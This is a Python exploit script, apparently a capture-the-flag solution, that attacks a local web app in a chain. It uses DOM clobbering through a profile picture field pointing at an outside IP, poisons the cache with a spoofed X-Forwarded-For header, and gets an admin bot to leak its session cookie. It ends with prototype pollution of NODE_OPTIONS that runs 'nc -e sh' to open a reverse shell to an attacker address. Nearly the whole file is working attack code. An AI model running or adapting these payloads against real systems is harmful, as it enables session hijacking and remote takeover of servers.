import requests
import random

'''
1. Register as any user and login
2. Set profile picture with dom cloberring the webpack leads to session hijacking
3. Trigger cache poison
4. Force bot to visit the admin cookies
5. Retrieve the admin cookies
6. Access manage users
7. Prototype pollution to RCE
8. Wait and listen
'''
baseUrl = "http://localhost:30001"
profileLocalUrl = "http://localhost:3000/profile"
X_Forwarded_For = {
    "X-Forwarded-For": "::ffff:127.0.0.1"
}
payload = {
    "profile_pic": "http://34.128.72.57/\" name=\"currentScript\" djumantoishere=\"test"
}

def GenerateUsername():
    return "COK" + str(random.randint(1, 999999))

# register
def Register(username):
    print("[+] Generate user: " + username)
    url = baseUrl + "/register"
    resp = requests.post(url, json={"username": username, "password": username})
    if resp.status_code == 200:
        print("[+] User created: " + username)

#login
def Login(username):
    url = baseUrl + "/login"
    resp = requests.post(url, json={"username": username, "password": username}, allow_redirects=False)
    if resp.status_code == 302:
        print("[+] Login success: " + username)
        set_cookie = resp.headers.get('Set-Cookie')
        session_value = set_cookie.split('session=')[1].split(';')[0]
        return session_value

#set profile
def SetProfile(token):
    url = baseUrl + "/profile"
    resp = requests.post(url, cookies={"session": token},json=payload)
    if resp.status_code == 200:
        print("[+] Profile set")

#Trigger Cache Poisson
def Poisson(token):
    url = baseUrl + "/profile"
    resp = requests.get(url, cookies={"session": token}, headers=X_Forwarded_For)
    print(resp.text)
    if resp.status_code == 200:
        print("[+] Cache Poisoned")

#Fuck The Bot
def StealCookies():
    url = baseUrl + "/report"
    resp = requests.post(url, headers={"Content-Type": "application/x-www-form-urlencoded"}, data="url="+profileLocalUrl)
    print(resp.text)
    if resp.status_code == 200:
        print("[+] Sucess")

#retrieve cookie
def RetriveCookie():
    cookie = input("insert your cookie ==>  ")
    return cookie

def AccessManageUsers(token):
    url = baseUrl + "/manage"
    resp = requests.get(url,cookies={"session": token})
    print(resp.status_code)
    print(resp.text)

def PrototypePolutionTrigger(token):
    payload = "username=b&profile_pic=https%3A%2F%2Favatar.iran.liara.run%2Fpublic&password=bb&constructor[prototype][NODE_OPTIONS]=--import=\"data:text/javascript,import child_process from 'node:child_process';child_process.exec('nc -e sh 10.10.14.7 1337')\""
    url = baseUrl + "/manage/1"
    resp = requests.post(url,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        cookies={"session": token},
        data=payload)
    return resp.status_code
    
    

def Exp():
    username = GenerateUsername()
    Register(username)
    token = Login(username)
    SetProfile(token)
    token = Login(username)
    print(token)
    token = Login(username)
    Poisson(token)
    StealCookies()
    adminToken = RetriveCookie()
    PrototypePolutionTrigger(adminToken)

if __name__ == "main":
    Exp()
